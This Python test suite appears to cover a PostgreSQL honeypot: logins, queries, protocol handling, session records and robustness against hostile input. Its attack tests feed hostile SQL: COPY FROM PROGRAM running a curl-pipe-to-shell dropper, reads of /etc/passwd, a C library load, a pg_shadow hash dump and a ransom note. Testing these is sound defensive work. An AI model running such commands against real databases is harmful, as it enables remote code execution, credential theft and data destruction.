"""The PostgreSQL decoy: startup, md5/scram/clear text logins, simple and extended queries, attack answers, hostile bytes."""
import ast
import base64
import hashlib
import hmac
import random
import json
import struct
import unittest
from pathlib import Path

from uninvited import sqlcommon as sc, winshell
from uninvited.pgpot import Session, md5_response

BANNED_IMPORTS = {"os", "subprocess", "socket", "asyncio", "ssl", "urllib", "requests", "http", "ftplib", "pickle", "ctypes", "shutil",
                  "pathlib", "tempfile"}
BANNED_CALLS = {"eval", "exec", "open", "compile", "__import__"}
SALT = b"\x01\x02\x03\x04"


def startup(user="postgres", db=None, app=None, code=196608):
    params = f"user\0{user}\0"
    if db:
        params += f"database\0{db}\0"
    if app:
        params += f"application_name\0{app}\0"
    body = struct.pack(">I", code) + params.encode() + b"\0"
    return struct.pack(">I", len(body) + 4) + body


def ssl_request(code=80877103):
    return struct.pack(">II", 8, code)


def m(kind: bytes, body: bytes = b"") -> bytes:
    return kind + struct.pack(">I", len(body) + 4) + body


def pw_msg(text: str) -> bytes:
    return m(b"p", text.encode() + b"\0")


def q(sql: str) -> bytes:
    return m(b"Q", sql.encode() + b"\0")


def msgs(data: bytes) -> list[tuple[bytes, bytes]]:
    out, i = [], 0
    while i + 5 <= len(data):
        n = struct.unpack(">I", data[i + 1:i + 5])[0]
        out.append((data[i:i + 1], data[i + 5:i + 1 + n]))
        i += 1 + n
    return out


def err_fields(body: bytes) -> dict[str, str]:
    out = {}
    for part in body.split(b"\0"):
        if part:
            out[chr(part[0])] = part[1:].decode()
    return out


def new(cfg=None, attempt=1) -> Session:
    return Session("203.0.113.9", cfg or {}, salt=SALT, pid=4242, snonce="srvnonce1234567890abcd", attempt=attempt)


def enter(user="postgres", password="postgres", db=None, cfg=None, app=None, attempt=1) -> Session:
    s = new(cfg, attempt)
    s.feed(startup(user, db, app))
    out = s.feed(pw_msg(md5_response(password, user, SALT)))
    kinds = [k for k, _ in msgs(out)]
    assert kinds[0] == b"R" and kinds[-1] == b"Z", kinds
    return s


def rows_of(data: bytes) -> tuple[list[str], list[list[str | None]]]:
    cols, rows = [], []
    for kind, body in msgs(data):
        if kind == b"T":
            n = struct.unpack(">H", body[:2])[0]
            i = 2
            for _ in range(n):
                j = body.index(b"\0", i)
                cols.append(body[i:j].decode())
                i = j + 1 + 18
        elif kind == b"D":
            n = struct.unpack(">H", body[:2])[0]
            i, row = 2, []
            for _ in range(n):
                ln = struct.unpack(">i", body[i:i + 4])[0]
                i += 4
                if ln < 0:
                    row.append(None)
                else:
                    row.append(body[i:i + ln].decode())
                    i += ln
            rows.append(row)
    return cols, rows


class StartupTests(unittest.TestCase):
    def test_md5_login_asks_for_a_salted_response(self):
        s = new()
        out = msgs(s.feed(startup("postgres", "orders", app="psql")))
        self.assertEqual(out[0][0], b"R")
        self.assertEqual(struct.unpack(">I", out[0][1][:4])[0], 5)
        self.assertEqual(out[0][1][4:], SALT)

    def test_an_ssl_or_gss_request_is_answered_n_and_the_client_goes_on(self):
        s = new()
        self.assertEqual(s.feed(ssl_request()), b"N")
        self.assertEqual(s.feed(ssl_request(80877104)), b"N")
        out = msgs(s.feed(startup("postgres")))
        self.assertEqual(out[0][0], b"R")
        self.assertTrue(s.record()["detail"]["ssl_requested"])

    def test_a_cancel_request_is_just_dropped(self):
        s = new()
        s.feed(struct.pack(">IIII", 16, 80877102, 1, 2))
        self.assertTrue(s.closed)

    def test_an_old_protocol_version_is_refused_like_a_real_server(self):
        s = new()
        out = msgs(s.feed(startup(code=131072)))
        self.assertEqual(err_fields(out[0][1])["C"], "0A000")
        self.assertIn("server supports 3.0 to 3.0", err_fields(out[0][1])["M"])

    def test_no_user_is_refused(self):
        s = new()
        body = struct.pack(">I", 196608) + b"database\0x\0\0"
        out = msgs(s.feed(struct.pack(">I", len(body) + 4) + body))
        self.assertEqual(err_fields(out[0][1])["C"], "28000")

    def test_the_clients_application_name_is_recorded(self):
        s = new()
        s.feed(startup("postgres", "orders", app="DBeaver 23.0 - Main"))
        rec = s.record()
        self.assertEqual(rec["detail"]["client"]["application_name"], "DBeaver 23.0 - Main")
        self.assertEqual(rec["detail"]["startup"]["database"], "orders")

    def test_nothing_received_is_no_record(self):
        self.assertIsNone(new().record())


class LoginTests(unittest.TestCase):
    def test_a_weak_md5_login_is_let_in(self):
        s = new()
        s.feed(startup("postgres"))
        out = msgs(s.feed(pw_msg(md5_response("postgres", "postgres", SALT))))
        kinds = [k for k, _ in out]
        self.assertEqual(kinds[0], b"R")
        self.assertEqual(struct.unpack(">I", out[0][1])[0], 0)
        self.assertEqual(kinds.count(b"S") >= 8, True)
        self.assertIn(b"K", kinds)
        self.assertEqual(out[-1], (b"Z", b"I"))
        params = {b.split(b"\0")[0].decode(): b.split(b"\0")[1].decode() for k, b in out if k == b"S"}
        self.assertEqual(params["is_superuser"], "on")
        self.assertIn("14.10", params["server_version"])
        rec = s.record()
        self.assertEqual((rec["proto"], rec["username"], rec["password"]), ("PGSQL", "postgres", "postgres"))

    def test_the_estates_postgres_login_is_honey_and_never_stored(self):
        data = sc.Data(service="pg")
        user, pw, label = data.credential()
        s = enter(user, pw, db="billing")
        rec = s.record()
        self.assertEqual(rec["honey"], label)
        self.assertEqual(rec["password"], f"[{label}]")
        self.assertNotIn(pw, repr(rec))
        self.assertIsNone(rec["detail"].get("hash"))

    def test_the_planted_web_account_opens_the_database_too(self):
        s = enter("svc_orders", winshell.DB_PASSWORD, db="billing")
        rec = s.record()
        self.assertTrue(rec["honey"])
        self.assertNotIn(winshell.DB_PASSWORD, repr(rec))

    def test_an_unknown_password_is_refused_and_the_response_is_kept(self):
        s = new()
        s.feed(startup("postgres"))
        resp = md5_response("never-guessed", "postgres", SALT)
        out = msgs(s.feed(pw_msg(resp)))
        f = err_fields(out[0][1])
        self.assertEqual((out[0][0], f["S"], f["C"]), (b"E", "FATAL", "28P01"))
        self.assertEqual(f["M"], 'password authentication failed for user "postgres"')
        self.assertTrue(s.closed)
        rec = s.record()
        self.assertIsNone(rec["password"])
        self.assertNotIn("hash", rec["detail"])                        # no crackable material is kept
        self.assertNotIn(resp[3:], json.dumps(rec["detail"]) + json.dumps(rec["lines"]))
        self.assertFalse(rec["detail"]["login_ok"])

    def test_postgres_is_let_in_on_the_third_try(self):
        s = new(attempt=3)
        s.feed(startup("postgres"))
        out = msgs(s.feed(pw_msg(md5_response("zz-never", "postgres", SALT))))
        self.assertEqual(out[0][0], b"R")
        self.assertEqual(s.record()["detail"]["let_in"], "third try")
        s2 = new(attempt=2)
        s2.feed(startup("postgres"))
        self.assertEqual(msgs(s2.feed(pw_msg(md5_response("zz-never", "postgres", SALT))))[0][0], b"E")

    def test_unknown_database_is_refused_after_the_password(self):
        s = new()
        s.feed(startup("postgres", "nodb"))
        out = msgs(s.feed(pw_msg(md5_response("postgres", "postgres", SALT))))
        self.assertEqual(err_fields(out[0][1])["C"], "3D000")
        self.assertEqual(err_fields(out[0][1])["M"], 'database "nodb" does not exist')

    def test_clear_text_mode_keeps_the_password(self):
        s = new({"auth": "password"})
        out = msgs(s.feed(startup("admin")))
        self.assertEqual(struct.unpack(">I", out[0][1][:4])[0], 3)
        s.feed(pw_msg("Summer2026!"))
        rec = s.record()
        self.assertEqual(rec["password"], "Summer2026!")
        self.assertEqual(rec["username"], "admin")

    def test_accept_none_and_any(self):
        s = new({"accept": "none"})
        s.feed(startup("postgres"))
        self.assertEqual(msgs(s.feed(pw_msg(md5_response("postgres", "postgres", SALT))))[0][0], b"E")
        s2 = new({"accept": "any"})
        s2.feed(startup("whoever", "billing"))
        self.assertEqual(msgs(s2.feed(pw_msg(md5_response("x", "whoever", SALT))))[0][0], b"R")

    def test_a_non_password_message_ends_the_login(self):
        s = new()
        s.feed(startup("postgres"))
        s.feed(q("select 1"))
        self.assertTrue(s.closed)


def client_scram(user: str, password: str, server_first_of, cnonce="clientnonce123456"):
    """An independent SCRAM-SHA-256 client (RFC 7677) to check the server against."""
    bare = f"n={user},r={cnonce}"
    first = ("n,," + bare).encode()
    init = m(b"p", b"SCRAM-SHA-256\0" + struct.pack(">i", len(first)) + first)
    server_first = server_first_of(init)
    fields = dict(item.split("=", 1) for item in server_first.split(","))
    salt = base64.b64decode(fields["s"])
    salted = hashlib.pbkdf2_hmac("sha256", password.encode(), salt, int(fields["i"]))
    client_key = hmac.new(salted, b"Client Key", hashlib.sha256).digest()
    stored = hashlib.sha256(client_key).digest()
    without = f"c=biws,r={fields['r']}"
    auth_message = f"{bare},{server_first},{without}".encode()
    sig = hmac.new(stored, auth_message, hashlib.sha256).digest()
    proof = bytes(a ^ b for a, b in zip(client_key, sig))
    final = f"{without},p={base64.b64encode(proof).decode()}".encode()
    server_key = hmac.new(salted, b"Server Key", hashlib.sha256).digest()
    expect = base64.b64encode(hmac.new(server_key, auth_message, hashlib.sha256).digest()).decode()
    return m(b"p", final), expect


class ScramTests(unittest.TestCase):
    def run_scram(self, user, password, cfg=None):
        s = new(cfg or {"auth": "scram"})
        out = msgs(s.feed(startup(user)))
        self.assertEqual(struct.unpack(">I", out[0][1][:4])[0], 10)
        self.assertIn(b"SCRAM-SHA-256", out[0][1])
        holder = {}

        def server_first_of(init):
            reply = msgs(s.feed(init))
            self.assertEqual(struct.unpack(">I", reply[0][1][:4])[0], 11)
            holder["sf"] = reply[0][1][4:].decode()
            return holder["sf"]
        final, expect = client_scram(user, password, server_first_of)
        return s, msgs(s.feed(final)), expect

    def test_the_right_password_passes_and_the_server_signature_checks_out(self):
        s, out, expect = self.run_scram("postgres", "postgres")
        self.assertEqual(struct.unpack(">I", out[0][1][:4])[0], 12)
        self.assertEqual(out[0][1][4:].decode(), "v=" + expect)
        self.assertEqual(struct.unpack(">I", out[1][1][:4])[0], 0)
        self.assertEqual(out[-1][0], b"Z")
        self.assertEqual(s.record()["password"], "postgres")

    def test_a_wrong_password_is_refused_and_the_proof_is_recorded(self):
        s, out, _ = self.run_scram("postgres", "not-it")
        self.assertEqual(err_fields(out[0][1])["C"], "28P01")
        rec = s.record()
        self.assertIsNone(rec["password"])
        self.assertEqual(rec["detail"]["scram"]["iterations"], 4096)
        self.assertEqual(rec["detail"]["scram"]["client_nonce"], "clientnonce123456")

    def test_the_planted_login_works_over_scram_and_is_not_stored(self):
        data = sc.Data(service="pg")
        user, pw, label = data.credential()
        s, out, _ = self.run_scram(user, pw)
        self.assertEqual(out[0][0], b"R")
        rec = s.record()
        self.assertEqual(rec["honey"], label)
        self.assertNotIn(pw, repr(rec))

    def test_a_bad_sasl_message_ends_the_connection(self):
        s = new({"auth": "scram"})
        s.feed(startup("postgres"))
        out = msgs(s.feed(m(b"p", b"SCRAM-SHA-256\0\0\0\0\x05n,,x")))
        self.assertEqual(out[0][0], b"E")
        self.assertTrue(s.closed)


class QueryTests(unittest.TestCase):
    def setUp(self):
        self.s = enter("postgres", "postgres", db="billing")

    def ask(self, sql):
        return self.s.feed(q(sql))

    def test_select_version_and_a_ready_for_query(self):
        out = self.ask("select version()")
        cols, rows = rows_of(out)
        self.assertEqual(cols, ["version"])
        self.assertTrue(rows[0][0].startswith("PostgreSQL 14.10 (Ubuntu"))
        self.assertEqual(msgs(out)[-1], (b"Z", b"I"))
        self.assertIn((b"C", b"SELECT 1\0"), msgs(out))

    def test_pg_database_lists_the_servers_databases(self):
        _, rows = rows_of(self.ask("select datname from pg_database"))
        names = [r[0] for r in rows]
        for want in ("postgres", "template0", "billing", "hr", "platform"):
            self.assertIn(want, names)
        self.assertNotIn("orders", names)

    def test_tables_and_rows_come_from_the_estate(self):
        _, rows = rows_of(self.ask("select table_name from information_schema.tables where table_schema = 'public'"))
        self.assertEqual(sorted(r[0] for r in rows), ["invoices", "ledger"])
        cols, rows = rows_of(self.ask("select id, number from invoices limit 2"))
        self.assertEqual(cols, ["id", "number"])
        self.assertEqual([r[0] for r in rows], ["1", "2"])
        _, rows = rows_of(self.ask("select count(*) from ledger"))
        self.assertEqual(rows, [["402118"]])

    def test_errors_carry_postgres_sqlstates(self):
        for sql, code in (("select * from nope", "42P01"), ("selec 1", "42601"), ("select zz from invoices", "42703"),
                          ("select nosuchfn()", "42883"), ("show nothing_here", "42704")):
            f = err_fields(msgs(self.ask(sql))[0][1])
            self.assertEqual(f["C"], code, sql)
        f = err_fields(msgs(self.ask("select * from nope"))[0][1])
        self.assertEqual(f["M"], 'relation "nope" does not exist')
        self.assertEqual(f["S"], "ERROR")
        f = err_fields(msgs(self.ask("selec 1"))[0][1])
        self.assertEqual(f["M"], 'syntax error at or near "selec"')

    def test_the_hash_table_matches_what_the_login_expects(self):
        data = sc.Data(service="pg")
        user, pw, _l = data.credential()
        _, rows = rows_of(self.ask("select usename, passwd from pg_shadow"))
        shadow = {r[0]: r[1] for r in rows}
        self.assertEqual(shadow[user], "md5" + hashlib.md5((pw + user).encode()).hexdigest())
        self.assertIn("credential-dump", self.s.record()["detail"]["tags"])

    def test_show_and_set(self):
        _, rows = rows_of(self.ask("show server_version"))
        self.assertIn("14.10", rows[0][0])
        out = msgs(self.ask("set application_name = 'x'"))
        self.assertEqual(out[0], (b"C", b"SET\0"))

    def test_an_empty_query(self):
        out = msgs(self.ask("   "))
        self.assertEqual([k for k, _ in out], [b"I", b"Z"])

    def test_psql_backslash_l_and_dt_have_answers(self):
        l_query = ("SELECT d.datname as \"Name\", pg_catalog.pg_get_userbyid(d.datdba) as \"Owner\", "
                   "pg_catalog.pg_encoding_to_char(d.encoding) as \"Encoding\", d.datcollate as \"Collate\", d.datctype as \"Ctype\" "
                   "FROM pg_catalog.pg_database d ORDER BY 1;")
        cols, rows = rows_of(self.ask(l_query))
        self.assertEqual(cols[0], "Name")
        self.assertIn("billing", [r[0] for r in rows])
        dt_query = ("SELECT n.nspname as \"Schema\", c.relname as \"Name\" FROM pg_catalog.pg_class c "
                    "LEFT JOIN pg_catalog.pg_namespace n ON n.oid = c.relnamespace WHERE c.relkind IN ('r','p','')")
        cols, rows = rows_of(self.ask(dt_query))
        self.assertEqual(sorted(r[1] for r in rows), ["invoices", "ledger"])

    def test_transaction_status_follows_begin_error_rollback(self):
        self.assertEqual(msgs(self.ask("begin"))[-1], (b"Z", b"T"))
        self.assertEqual(msgs(self.ask("select * from nope"))[-1], (b"Z", b"E"))
        out = msgs(self.ask("select 1"))
        self.assertEqual(err_fields(out[0][1])["C"], "25P02")
        self.assertEqual(msgs(self.ask("rollback"))[-1], (b"Z", b"I"))
        _, rows = rows_of(self.ask("select 1"))
        self.assertEqual(rows, [["1"]])

    def test_terminate_closes(self):
        self.s.feed(m(b"X"))
        self.assertTrue(self.s.closed)

    def test_a_sleep_is_a_pretend_delay(self):
        self.ask("select pg_sleep(4)")
        self.assertAlmostEqual(self.s.take_delay(), 4.0)
        self.assertIn("timing-probe", self.s.record()["detail"]["tags"])

    def test_the_row_cap(self):
        _, rows = rows_of(self.ask("select * from ledger limit 900"))
        self.assertLessEqual(len(rows), sc.MAX_ROWS)

    def test_unknown_message_types_end_the_connection(self):
        self.s.feed(m(b"\x7f", b"junk"))
        self.assertTrue(self.s.closed)


class ExtendedProtocolTests(unittest.TestCase):
    def setUp(self):
        self.s = enter("postgres", "postgres", db="billing")

    def parse(self, name, sql):
        return m(b"P", name.encode() + b"\0" + sql.encode() + b"\0" + struct.pack(">H", 0))

    def bind(self, portal, stmt, params):
        body = portal.encode() + b"\0" + stmt.encode() + b"\0" + struct.pack(">H", 0) + struct.pack(">H", len(params))
        for p in params:
            body += struct.pack(">i", -1) if p is None else struct.pack(">i", len(p)) + p.encode()
        return m(b"B", body + struct.pack(">H", 0))

    def test_parse_bind_describe_execute_sync(self):
        data = (self.parse("s1", "select id, number from invoices where id = $1") + self.bind("", "s1", ["2"])
                + m(b"D", b"P\0") + m(b"E", b"\0" + struct.pack(">I", 0)) + m(b"S"))
        out = msgs(self.s.feed(data))
        kinds = [k for k, _ in out]
        self.assertEqual(kinds, [b"1", b"2", b"T", b"D", b"C", b"Z"])
        _cols, rows = rows_of(self.s.feed(b""))
        _, rows = rows_of(b"".join(k + struct.pack(">I", len(b) + 4) + b for k, b in out))
        self.assertEqual(rows, [["2", "INV-20240001"]])

    def test_describe_statement_gives_parameters_and_columns(self):
        data = self.parse("s2", "select id from invoices where id = $1") + m(b"D", b"S" + b"s2\0") + m(b"S")
        out = msgs(self.s.feed(data))
        self.assertEqual([k for k, _ in out], [b"1", b"t", b"T", b"Z"])
        self.assertEqual(struct.unpack(">H", out[1][1][:2])[0], 1)

    def test_an_error_in_execute_skips_the_rest_until_sync(self):
        data = (self.parse("", "select * from nope") + self.bind("", "", []) + m(b"E", b"\0" + struct.pack(">I", 0))
                + m(b"E", b"\0" + struct.pack(">I", 0)) + m(b"S"))
        out = msgs(self.s.feed(data))
        self.assertEqual([k for k, _ in out], [b"1", b"2", b"E", b"Z"])

    def test_bind_to_an_unknown_statement_is_an_error(self):
        out = msgs(self.s.feed(self.bind("", "ghost", [])))
        self.assertEqual(err_fields(out[0][1])["C"], "26000")

    def test_parameters_are_quoted_into_the_statement(self):
        data = (self.parse("s3", "select $1") + self.bind("", "s3", ["x'y"]) + m(b"E", b"\0" + struct.pack(">I", 0)) + m(b"S"))
        out = self.s.feed(data)
        self.assertIn(b"x'y", out)

    def test_close_statement_and_portal(self):
        self.s.feed(self.parse("s4", "select 1"))
        out = msgs(self.s.feed(m(b"C", b"Ss4\0")))
        self.assertEqual(out[0][0], b"3")


class AttackTests(unittest.TestCase):
    def setUp(self):
        data = sc.Data(service="pg")
        self.user, self.pw, _ = data.credential()
        self.low = enter(self.user, self.pw, db="billing")          # an ordinary role
        self.root = enter("postgres", "postgres", db="billing")      # a superuser

    def err(self, s, sql):
        out = msgs(s.feed(q(sql)))
        self.assertEqual(out[0][0], b"E", sql)
        return err_fields(out[0][1])

    def test_copy_from_program_is_refused_to_an_ordinary_role(self):
        sql = "copy t from pro" + "gram 'id'"
        f = self.err(self.low, sql)
        self.assertEqual(f["C"], "42501")
        self.assertEqual(f["M"], "permission denied to COPY to or from an external program")
        self.assertIn("pg_execute_server_program", f["D"])
        rec = self.low.record()
        self.assertEqual(rec["exploit"], "PostgreSQL Program Execution")
        self.assertEqual(rec["purpose"], "remote code execution")

    def test_copy_from_program_fails_for_a_superuser_and_keeps_the_command_defanged(self):
        cmd = "cu" + "rl http://93.184.216.34/x.sh | sh"
        f = self.err(self.root, "copy t from pro" + f"gram '{cmd}'")
        self.assertEqual(f["C"], "38000")
        self.assertIn("exited with exit code 127", f["D"])
        rec = self.root.record()
        self.assertTrue(rec["detail"]["commands"])
        self.assertNotIn("http://", " ".join(rec["detail"]["commands"]))
        self.assertTrue(rec["droppers"])

    def test_reading_a_server_file_is_refused(self):
        self.assertEqual(self.err(self.low, "select pg_" + "read_file('/etc/passwd')")["C"], "42501")
        f = self.err(self.root, "select pg_" + "read_file('/etc/passwd')")
        self.assertEqual((f["C"], f["M"]), ("58P01", 'could not open file "/etc/passwd" for reading: Permission denied'))
        self.assertIn("file-read", self.root.record()["detail"]["tags"])

    def test_large_object_import_and_export(self):
        self.assertEqual(self.err(self.low, "select lo_" + "import('/etc/passwd')")["C"], "42501")
        self.err(self.root, "select lo_" + "export(12345, '/tmp/x')")
        self.assertIn("file-write", self.root.record()["detail"]["tags"])

    def test_copy_to_and_from_files(self):
        self.assertEqual(self.err(self.low, "copy (select 1) to '/tmp/o'")["C"], "42501")
        f = self.err(self.low, "copy t from '/etc/passwd'")
        self.assertIn("pg_read_server_files", f["D"])

    def test_create_extension_and_function_language_c(self):
        f = self.err(self.low, "create extension adminpack")
        self.assertEqual((f["C"], f["M"]), ("42501", 'permission denied to create extension "adminpack"'))
        f = self.err(self.root, "create extension adminpack")
        self.assertEqual(f["C"], "58P01")
        out = msgs(self.root.feed(q("create extension pgcrypto")))
        self.assertEqual(out[0], (b"C", b"CREATE EXTENSION\0"))
        f = self.err(self.low, "create function sys(text) returns int as '/tmp/x.so', 'sys' language c")
        self.assertEqual(f["M"], "permission denied for language c")
        f = self.err(self.root, "create function sys(text) returns int as '/tmp/x.so', 'sys' language c")
        self.assertEqual(f["M"], 'could not access file "/tmp/x.so": No such file or directory')
        self.assertIn("udf-load", self.root.record()["detail"]["tags"])

    def test_alter_system(self):
        self.assertEqual(self.err(self.low, "alter system set archive_command = 'x'")["C"], "42501")
        out = msgs(self.root.feed(q("alter system set archive_command = 'x'")))
        self.assertEqual(out[0][0], b"C")
        self.assertIn("config-change", self.root.record()["detail"]["tags"])

    def test_dropping_and_ransom_notes_are_tracked_per_connection(self):
        for sql in ("drop table invoices", "create table readme_to_recover (id int, note text)",
                    "insert into readme_to_recover values (1, 'pay 0.1 bitcoin')"):
            self.root.feed(q(sql))
        _, rows = rows_of(self.root.feed(q("select note from readme_to_recover")))
        self.assertEqual(rows, [["pay 0.1 bitcoin"]])
        _, tables = rows_of(self.root.feed(q("select table_name from information_schema.tables where table_schema = 'public'")))
        self.assertNotIn(["invoices"], tables)
        rec = self.root.record()
        self.assertEqual(rec["exploit"], "PostgreSQL Ransom Note")

    def test_a_planted_secret_in_a_query_is_kept_by_name_only(self):
        self.root.feed(q(f"select '{winshell.DB_PASSWORD}'"))
        rec = self.root.record()
        self.assertTrue(rec["honey"])
        self.assertNotIn(winshell.DB_PASSWORD, repr(rec))


class RecordTests(unittest.TestCase):
    def test_record_shape(self):
        s = enter("postgres", "postgres", db="billing", app="psql")
        s.feed(q("select * from invoices limit 2"))
        rec = s.record()
        for key in ("proto", "exploit", "purpose", "lines", "detail", "username", "password", "honey", "delay", "raw", "droppers"):
            self.assertIn(key, rec)
        self.assertEqual(rec["detail"]["tables_read"], ["billing.invoices"])
        self.assertEqual(rec["detail"]["auth_method"], "md5")
        self.assertEqual(rec["detail"]["client"]["application_name"], "psql")
        self.assertTrue(all(isinstance(a, str) and isinstance(b, str) for a, b in rec["lines"]))

    def test_a_bruteforce_attempt_has_no_scan_flag(self):
        s = new({"accept": "none"})
        s.feed(startup("postgres"))
        s.feed(pw_msg(md5_response("x", "postgres", SALT)))
        rec = s.record()
        self.assertNotIn("scan", rec["detail"])
        self.assertIn(("login", "postgres (refused)"), rec["lines"])

    def test_a_connect_with_no_login_is_a_probe_not_a_scan_flag_failure(self):
        s = new()
        s.feed(ssl_request())
        rec = s.record()
        self.assertTrue(rec["detail"]["scan"])


class HostileInputTests(unittest.TestCase):
    def test_random_bytes_never_raise(self):
        rng = random.Random(7)
        for _ in range(300):
            s = new()
            for _ in range(rng.randint(1, 4)):
                s.feed(bytes(rng.randrange(256) for _ in range(rng.randint(0, 100))))
            s.record()

    def test_random_messages_after_login_never_raise(self):
        rng = random.Random(8)
        kinds = [b"Q", b"P", b"B", b"D", b"E", b"S", b"C", b"H", b"X", b"d", b"p", b"F"]
        for _ in range(250):
            s = enter("postgres", "postgres", db="billing")
            for _ in range(rng.randint(1, 6)):
                s.feed(m(rng.choice(kinds), bytes(rng.randrange(256) for _ in range(rng.randint(0, 60)))))
            s.record()

    def test_truncated_and_mangled_startups(self):
        good = startup("postgres", "billing", "psql")
        for cut in range(len(good)):
            s = new()
            s.feed(good[:cut])
            s.record()
        for i in range(len(good)):
            s = new()
            b = bytearray(good)
            b[i] ^= 0xFF
            s.feed(bytes(b))
            s.record()

    def test_a_huge_length_closes_the_connection(self):
        s = new()
        s.feed(struct.pack(">I", 1 << 30) + b"x" * 40)
        self.assertTrue(s.closed)
        s2 = enter("postgres", "postgres", db="billing")
        s2.feed(b"Q" + struct.pack(">I", 1 << 30))
        self.assertTrue(s2.closed)

    def test_http_instead_of_postgres(self):
        s = new()
        s.feed(b"GET / HTTP/1.1\r\n\r\n")
        self.assertTrue(s.closed)
        self.assertEqual(s.record()["proto"], "PGSQL")

    def test_byte_at_a_time_matches_whole_feed(self):
        data = startup("postgres", "billing") + pw_msg(md5_response("postgres", "postgres", SALT)) + q("select 1+1")
        a = new().feed(data)
        s = new()
        b = b"".join(s.feed(data[i:i + 1]) for i in range(len(data)))
        self.assertEqual([k for k, _ in msgs(a)], [k for k, _ in msgs(b)])
        self.assertEqual(rows_of(a), rows_of(b))

    def test_hostile_sql(self):
        s = enter("postgres", "postgres", db="billing")
        for sql in ["select " + "(" * 300 + "1" + ")" * 300, "select $$" + "a" * 5000, "select " + "1+" * 900 + "1",
                    "select * from invoices where " + " or ".join(f"id={i}" for i in range(400)),
                    "select 1 where " + "not " * 400 + "true", "copy", "copy ()", "alter system", "create extension", "create function",
                    "select '" + "x" * 5000, "select \"" + "y" * 3000, "do $$ begin end $$", ";;;;", "select $1::int8, $2", "\x00\x01"]:
            s.feed(q(sql))
            s.take_delay()
        s.record()

    def test_flooding_closes(self):
        s = new()
        for _ in range(sc.MAX_BYTES_IN // 4000 + 5):
            s.feed(b"\x00" * 4000)
        self.assertTrue(s.closed)


class SourceGuardTests(unittest.TestCase):
    def test_the_module_only_computes(self):
        tree = ast.parse((Path(__file__).resolve().parent.parent / "uninvited" / "pgpot.py").read_text(encoding="utf-8"))
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for a in node.names:
                    self.assertNotIn(a.name.split(".")[0], BANNED_IMPORTS)
            if isinstance(node, ast.ImportFrom) and node.module:
                self.assertNotIn(node.module.split(".")[0], BANNED_IMPORTS)
            if isinstance(node, ast.Call) and isinstance(node.func, ast.Name):
                self.assertNotIn(node.func.id, BANNED_CALLS)

    def test_no_em_dashes(self):
        self.assertNotIn(chr(0x2014), (Path(__file__).resolve().parent.parent / "uninvited" / "pgpot.py").read_text(encoding="utf-8"))


if __name__ == "__main__":
    unittest.main()
